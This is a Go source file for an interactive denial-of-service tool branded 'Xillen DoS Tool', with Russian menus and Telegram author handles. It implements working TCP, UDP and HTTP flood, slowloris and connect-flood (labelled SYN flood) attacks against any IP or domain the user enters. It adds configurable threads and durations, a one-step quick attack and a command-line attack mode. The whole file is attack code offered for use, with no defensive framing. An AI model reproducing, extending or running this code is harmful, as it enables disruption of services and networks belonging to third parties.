package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

var author = "t.me/Bengamin_Button t.me/XillenAdapter"

type AttackConfig struct {
	Target     string `json:"target"`
	Port       int    `json:"port"`
	Threads    int    `json:"threads"`
	Duration   int    `json:"duration_seconds"`
	PacketSize int    `json:"packet_size"`
	Delay      int    `json:"delay_ms"`
	Method     string `json:"method"`
}

type AttackResult struct {
	Target      string    `json:"target"`
	StartTime   time.Time `json:"start_time"`
	EndTime     time.Time `json:"end_time"`
	Duration    int64     `json:"duration_ms"`
	PacketsSent int64     `json:"packets_sent"`
	BytesSent   int64     `json:"bytes_sent"`
	SuccessRate float64   `json:"success_rate"`
	Errors      int64     `json:"errors"`
	Method      string    `json:"method"`
}

type DoSTool struct {
	configs       []AttackConfig
	results       []AttackResult
	mu            sync.RWMutex
	statistics    Statistics
	attackMethods map[string]func(AttackConfig) AttackResult
}

type Statistics struct {
	TotalAttacks  int64     `json:"total_attacks"`
	TotalPackets  int64     `json:"total_packets"`
	TotalBytes    int64     `json:"total_bytes"`
	TotalDuration int64     `json:"total_duration_ms"`
	StartTime     time.Time `json:"start_time"`
	LastAttack    time.Time `json:"last_attack"`
	SuccessRate   float64   `json:"success_rate"`
	Errors        int64     `json:"errors"`
}

func NewDoSTool() *DoSTool {
	tool := &DoSTool{
		configs:       make([]AttackConfig, 0),
		results:       make([]AttackResult, 0),
		statistics:    Statistics{StartTime: time.Now()},
		attackMethods: make(map[string]func(AttackConfig) AttackResult),
	}

	tool.setupAttackMethods()
	return tool
}

func (d *DoSTool) setupAttackMethods() {
	d.attackMethods["tcp_flood"] = d.tcpFlood
	d.attackMethods["udp_flood"] = d.udpFlood
	d.attackMethods["http_flood"] = d.httpFlood
	d.attackMethods["slowloris"] = d.slowloris
	d.attackMethods["syn_flood"] = d.synFlood
}

func (d *DoSTool) tcpFlood(config AttackConfig) AttackResult {
	result := AttackResult{
		Target:    config.Target,
		StartTime: time.Now(),
		Method:    "TCP Flood",
	}

	var wg sync.WaitGroup
	var packetsSent, bytesSent, errors int64
	var mu sync.Mutex

	for i := 0; i < config.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			start := time.Now()
			for time.Since(start) < time.Duration(config.Duration)*time.Second {
				conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", config.Target, config.Port), 5*time.Second)
				if err != nil {
					mu.Lock()
					errors++
					mu.Unlock()
					continue
				}

				data := make([]byte, config.PacketSize)
				for j := range data {
					data[j] = byte(j % 256)
				}

				_, err = conn.Write(data)
				if err == nil {
					mu.Lock()
					packetsSent++
					bytesSent += int64(len(data))
					mu.Unlock()
				} else {
					mu.Lock()
					errors++
					mu.Unlock()
				}

				conn.Close()

				if config.Delay > 0 {
					time.Sleep(time.Duration(config.Delay) * time.Millisecond)
				}
			}
		}()
	}

	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime).Milliseconds()
	result.PacketsSent = packetsSent
	result.BytesSent = bytesSent
	result.Errors = errors

	if packetsSent > 0 {
		result.SuccessRate = float64(packetsSent) / float64(packetsSent+errors) * 100
	}

	return result
}

func (d *DoSTool) udpFlood(config AttackConfig) AttackResult {
	result := AttackResult{
		Target:    config.Target,
		StartTime: time.Now(),
		Method:    "UDP Flood",
	}

	var wg sync.WaitGroup
	var packetsSent, bytesSent, errors int64
	var mu sync.Mutex

	for i := 0; i < config.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			conn, err := net.Dial("udp", fmt.Sprintf("%s:%d", config.Target, config.Port))
			if err != nil {
				mu.Lock()
				errors++
				mu.Unlock()
				return
			}
			defer conn.Close()

			start := time.Now()
			for time.Since(start) < time.Duration(config.Duration)*time.Second {
				data := make([]byte, config.PacketSize)
				for j := range data {
					data[j] = byte(j % 256)
				}

				_, err = conn.Write(data)
				if err == nil {
					mu.Lock()
					packetsSent++
					bytesSent += int64(len(data))
					mu.Unlock()
				} else {
					mu.Lock()
					errors++
					mu.Unlock()
				}

				if config.Delay > 0 {
					time.Sleep(time.Duration(config.Delay) * time.Millisecond)
				}
			}
		}()
	}

	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime).Milliseconds()
	result.PacketsSent = packetsSent
	result.BytesSent = bytesSent
	result.Errors = errors

	if packetsSent > 0 {
		result.SuccessRate = float64(packetsSent) / float64(packetsSent+errors) * 100
	}

	return result
}

func (d *DoSTool) httpFlood(config AttackConfig) AttackResult {
	result := AttackResult{
		Target:    config.Target,
		StartTime: time.Now(),
		Method:    "HTTP Flood",
	}

	var wg sync.WaitGroup
	var packetsSent, bytesSent, errors int64
	var mu sync.Mutex

	httpRequest := fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n\r\n", config.Target)

	for i := 0; i < config.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			start := time.Now()
			for time.Since(start) < time.Duration(config.Duration)*time.Second {
				conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", config.Target, config.Port), 5*time.Second)
				if err != nil {
					mu.Lock()
					errors++
					mu.Unlock()
					continue
				}

				_, err = conn.Write([]byte(httpRequest))
				if err == nil {
					mu.Lock()
					packetsSent++
					bytesSent += int64(len(httpRequest))
					mu.Unlock()
				} else {
					mu.Lock()
					errors++
					mu.Unlock()
				}

				conn.Close()

				if config.Delay > 0 {
					time.Sleep(time.Duration(config.Delay) * time.Millisecond)
				}
			}
		}()
	}

	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime).Milliseconds()
	result.PacketsSent = packetsSent
	result.BytesSent = bytesSent
	result.Errors = errors

	if packetsSent > 0 {
		result.SuccessRate = float64(packetsSent) / float64(packetsSent+errors) * 100
	}

	return result
}

func (d *DoSTool) slowloris(config AttackConfig) AttackResult {
	result := AttackResult{
		Target:    config.Target,
		StartTime: time.Now(),
		Method:    "Slowloris",
	}

	var wg sync.WaitGroup
	var packetsSent, bytesSent, errors int64
	var mu sync.Mutex

	for i := 0; i < config.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", config.Target, config.Port), 5*time.Second)
			if err != nil {
				mu.Lock()
				errors++
				mu.Unlock()
				return
			}
			defer conn.Close()

			httpRequest := fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\n", config.Target)
			_, err = conn.Write([]byte(httpRequest))
			if err != nil {
				mu.Lock()
				errors++
				mu.Unlock()
				return
			}

			mu.Lock()
			packetsSent++
			bytesSent += int64(len(httpRequest))
			mu.Unlock()

			start := time.Now()
			for time.Since(start) < time.Duration(config.Duration)*time.Second {
				time.Sleep(10 * time.Second)

				_, err = conn.Write([]byte("X-a: b\r\n"))
				if err != nil {
					break
				}

				mu.Lock()
				packetsSent++
				bytesSent += 8
				mu.Unlock()
			}
		}()
	}

	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime).Milliseconds()
	result.PacketsSent = packetsSent
	result.BytesSent = bytesSent
	result.Errors = errors

	if packetsSent > 0 {
		result.SuccessRate = float64(packetsSent) / float64(packetsSent+errors) * 100
	}

	return result
}

func (d *DoSTool) synFlood(config AttackConfig) AttackResult {
	result := AttackResult{
		Target:    config.Target,
		StartTime: time.Now(),
		Method:    "SYN Flood",
	}

	var wg sync.WaitGroup
	var packetsSent, bytesSent, errors int64
	var mu sync.Mutex

	for i := 0; i < config.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			start := time.Now()
			for time.Since(start) < time.Duration(config.Duration)*time.Second {
				conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", config.Target, config.Port), 1*time.Second)
				if err != nil {
					mu.Lock()
					errors++
					mu.Unlock()
					continue
				}

				mu.Lock()
				packetsSent++
				bytesSent += 64
				mu.Unlock()

				conn.Close()

				if config.Delay > 0 {
					time.Sleep(time.Duration(config.Delay) * time.Millisecond)
				}
			}
		}()
	}

	wg.Wait()

	result.EndTime = time.Now()
	result.Duration = result.EndTime.Sub(result.StartTime).Milliseconds()
	result.PacketsSent = packetsSent
	result.BytesSent = bytesSent
	result.Errors = errors

	if packetsSent > 0 {
		result.SuccessRate = float64(packetsSent) / float64(packetsSent+errors) * 100
	}

	return result
}

func (d *DoSTool) AddAttack(config AttackConfig) {
	d.mu.Lock()
	defer d.mu.Unlock()

	d.configs = append(d.configs, config)
	fmt.Printf("✅ Атака добавлена: %s -> %s:%d (%s)\n",
		config.Method, config.Target, config.Port, config.Method)
}

func (d *DoSTool) ExecuteAttack(config AttackConfig) AttackResult {
	fmt.Printf("🚀 Запуск атаки: %s -> %s:%d (%s)\n",
		config.Method, config.Target, config.Port, config.Method)

	method, exists := d.attackMethods[config.Method]
	if !exists {
		fmt.Printf("❌ Неизвестный метод атаки: %s\n", config.Method)
		return AttackResult{Errors: 1}
	}

	result := method(config)

	d.mu.Lock()
	d.results = append(d.results, result)
	d.statistics.TotalAttacks++
	d.statistics.TotalPackets += result.PacketsSent
	d.statistics.TotalBytes += result.BytesSent
	d.statistics.TotalDuration += result.Duration
	d.statistics.LastAttack = time.Now()
	d.statistics.Errors += result.Errors
	d.mu.Unlock()

	fmt.Printf("✅ Атака завершена: %d пакетов, %d байт, %.2f%% успех\n",
		result.PacketsSent, result.BytesSent, result.SuccessRate)

	return result
}

func (d *DoSTool) ShowResults() {
	d.mu.RLock()
	defer d.mu.RUnlock()

	fmt.Println("\n=== РЕЗУЛЬТАТЫ АТАК ===")
	fmt.Printf("%-20s %-12s %-10s %-12s %-8s %-8s %-8s\n",
		"Цель", "Метод", "Пакеты", "Байты", "Ошибки", "Успех%", "Время(мс)")
	fmt.Println(strings.Repeat("-", 90))

	for _, result := range d.results {
		fmt.Printf("%-20s %-12s %-10d %-12d %-8d %-8.2f %-8d\n",
			result.Target, result.Method, result.PacketsSent,
			result.BytesSent, result.Errors, result.SuccessRate, result.Duration)
	}
}

func (d *DoSTool) ShowStatistics() {
	d.mu.RLock()
	defer d.mu.RUnlock()

	uptime := time.Since(d.statistics.StartTime)

	fmt.Println("\n=== СТАТИСТИКА ===")
	fmt.Printf("Автор: %s\n", author)
	fmt.Printf("Время работы: %v\n", uptime)
	fmt.Printf("Всего атак: %d\n", d.statistics.TotalAttacks)
	fmt.Printf("Всего пакетов: %d\n", d.statistics.TotalPackets)
	fmt.Printf("Всего байт: %d\n", d.statistics.TotalBytes)
	fmt.Printf("Общее время: %d мс\n", d.statistics.TotalDuration)
	fmt.Printf("Ошибок: %d\n", d.statistics.Errors)
	fmt.Printf("Последняя атака: %s\n", d.statistics.LastAttack.Format("15:04:05"))

	if d.statistics.TotalPackets > 0 {
		avgSuccess := float64(d.statistics.TotalPackets) / float64(d.statistics.TotalPackets+d.statistics.Errors) * 100
		fmt.Printf("Средний успех: %.2f%%\n", avgSuccess)
	}
}

func (d *DoSTool) SaveResults(filename string) error {
	d.mu.RLock()
	defer d.mu.RUnlock()

	data := map[string]interface{}{
		"metadata": map[string]interface{}{
			"author":     author,
			"timestamp":  time.Now().Format(time.RFC3339),
			"version":    "2.0.0",
			"statistics": d.statistics,
		},
		"results": d.results,
		"configs": d.configs,
	}

	jsonData, err := json.MarshalIndent(data, "", "  ")
	if err != nil {
		return err
	}

	return os.WriteFile(filename, jsonData, 0644)
}

func (d *DoSTool) LoadResults(filename string) error {
	data, err := os.ReadFile(filename)
	if err != nil {
		return err
	}

	var resultData map[string]interface{}
	if err := json.Unmarshal(data, &resultData); err != nil {
		return err
	}

	if results, ok := resultData["results"].([]interface{}); ok {
		for _, r := range results {
			if resultBytes, err := json.Marshal(r); err == nil {
				var result AttackResult
				if err := json.Unmarshal(resultBytes, &result); err == nil {
					d.results = append(d.results, result)
				}
			}
		}
	}

	return nil
}

func (d *DoSTool) InteractiveMode() {
	scanner := bufio.NewScanner(os.Stdin)

	for {
		fmt.Println("\n💥 Xillen DoS Tool")
		fmt.Printf("👨‍💻 Автор: %s\n", author)
		fmt.Println("\nОпции:")
		fmt.Println("1. Добавить атаку")
		fmt.Println("2. Выполнить атаку")
		fmt.Println("3. Показать результаты")
		fmt.Println("4. Показать статистику")
		fmt.Println("5. Сохранить результаты")
		fmt.Println("6. Загрузить результаты")
		fmt.Println("7. Создать быструю атаку")
		fmt.Println("8. Показать методы атак")
		fmt.Println("0. Выход")

		fmt.Print("\nВыберите опцию: ")
		scanner.Scan()
		choice := scanner.Text()

		switch choice {
		case "1":
			d.addAttackInteractive(scanner)

		case "2":
			d.executeAttackInteractive(scanner)

		case "3":
			d.ShowResults()

		case "4":
			d.ShowStatistics()

		case "5":
			fmt.Print("Введите имя файла: ")
			scanner.Scan()
			filename := scanner.Text()
			if err := d.SaveResults(filename); err != nil {
				fmt.Printf("❌ Ошибка сохранения: %v\n", err)
			} else {
				fmt.Printf("✅ Результаты сохранены в %s\n", filename)
			}

		case "6":
			fmt.Print("Введите имя файла: ")
			scanner.Scan()
			filename := scanner.Text()
			if err := d.LoadResults(filename); err != nil {
				fmt.Printf("❌ Ошибка загрузки: %v\n", err)
			} else {
				fmt.Printf("✅ Результаты загружены из %s\n", filename)
			}

		case "7":
			d.quickAttack(scanner)

		case "8":
			fmt.Println("\n📋 Доступные методы атак:")
			for method := range d.attackMethods {
				fmt.Printf("   - %s\n", method)
			}

		case "0":
			fmt.Println("👋 До свидания!")
			return

		default:
			fmt.Println("❌ Неверный выбор")
		}
	}
}

func (d *DoSTool) addAttackInteractive(scanner *bufio.Scanner) {
	fmt.Print("Цель (IP/домен): ")
	scanner.Scan()
	target := scanner.Text()

	fmt.Print("Порт: ")
	scanner.Scan()
	portStr := scanner.Text()
	port, _ := strconv.Atoi(portStr)

	fmt.Print("Потоки: ")
	scanner.Scan()
	threadsStr := scanner.Text()
	threads, _ := strconv.Atoi(threadsStr)

	fmt.Print("Длительность (сек): ")
	scanner.Scan()
	durationStr := scanner.Text()
	duration, _ := strconv.Atoi(durationStr)

	fmt.Print("Размер пакета: ")
	scanner.Scan()
	packetSizeStr := scanner.Text()
	packetSize, _ := strconv.Atoi(packetSizeStr)

	fmt.Print("Задержка (мс): ")
	scanner.Scan()
	delayStr := scanner.Text()
	delay, _ := strconv.Atoi(delayStr)

	fmt.Print("Метод (tcp_flood/udp_flood/http_flood/slowloris/syn_flood): ")
	scanner.Scan()
	method := scanner.Text()

	config := AttackConfig{
		Target:     target,
		Port:       port,
		Threads:    threads,
		Duration:   duration,
		PacketSize: packetSize,
		Delay:      delay,
		Method:     method,
	}

	d.AddAttack(config)
}

func (d *DoSTool) executeAttackInteractive(scanner *bufio.Scanner) {
	if len(d.configs) == 0 {
		fmt.Println("❌ Нет настроенных атак")
		return
	}

	fmt.Println("Выберите атаку:")
	for i, config := range d.configs {
		fmt.Printf("%d. %s -> %s:%d (%s)\n", i+1, config.Method, config.Target, config.Port, config.Method)
	}

	fmt.Print("Номер атаки: ")
	scanner.Scan()
	choiceStr := scanner.Text()
	choice, _ := strconv.Atoi(choiceStr)

	if choice > 0 && choice <= len(d.configs) {
		d.ExecuteAttack(d.configs[choice-1])
	} else {
		fmt.Println("❌ Неверный выбор")
	}
}

func (d *DoSTool) quickAttack(scanner *bufio.Scanner) {
	fmt.Print("Цель: ")
	scanner.Scan()
	target := scanner.Text()

	fmt.Print("Порт: ")
	scanner.Scan()
	portStr := scanner.Text()
	port, _ := strconv.Atoi(portStr)

	config := AttackConfig{
		Target:     target,
		Port:       port,
		Threads:    50,
		Duration:   30,
		PacketSize: 1024,
		Delay:      0,
		Method:     "tcp_flood",
	}

	fmt.Printf("🚀 Быстрая атака: %s:%d\n", target, port)
	d.ExecuteAttack(config)
}

func main() {
	fmt.Println(author)

	tool := NewDoSTool()

	if len(os.Args) > 1 {
		switch os.Args[1] {
		case "attack":
			if len(os.Args) > 4 {
				target := os.Args[2]
				port, _ := strconv.Atoi(os.Args[3])
				method := os.Args[4]

				config := AttackConfig{
					Target:     target,
					Port:       port,
					Threads:    10,
					Duration:   60,
					PacketSize: 1024,
					Delay:      0,
					Method:     method,
				}

				tool.ExecuteAttack(config)
				return
			}
		}
	}

	tool.InteractiveMode()
}
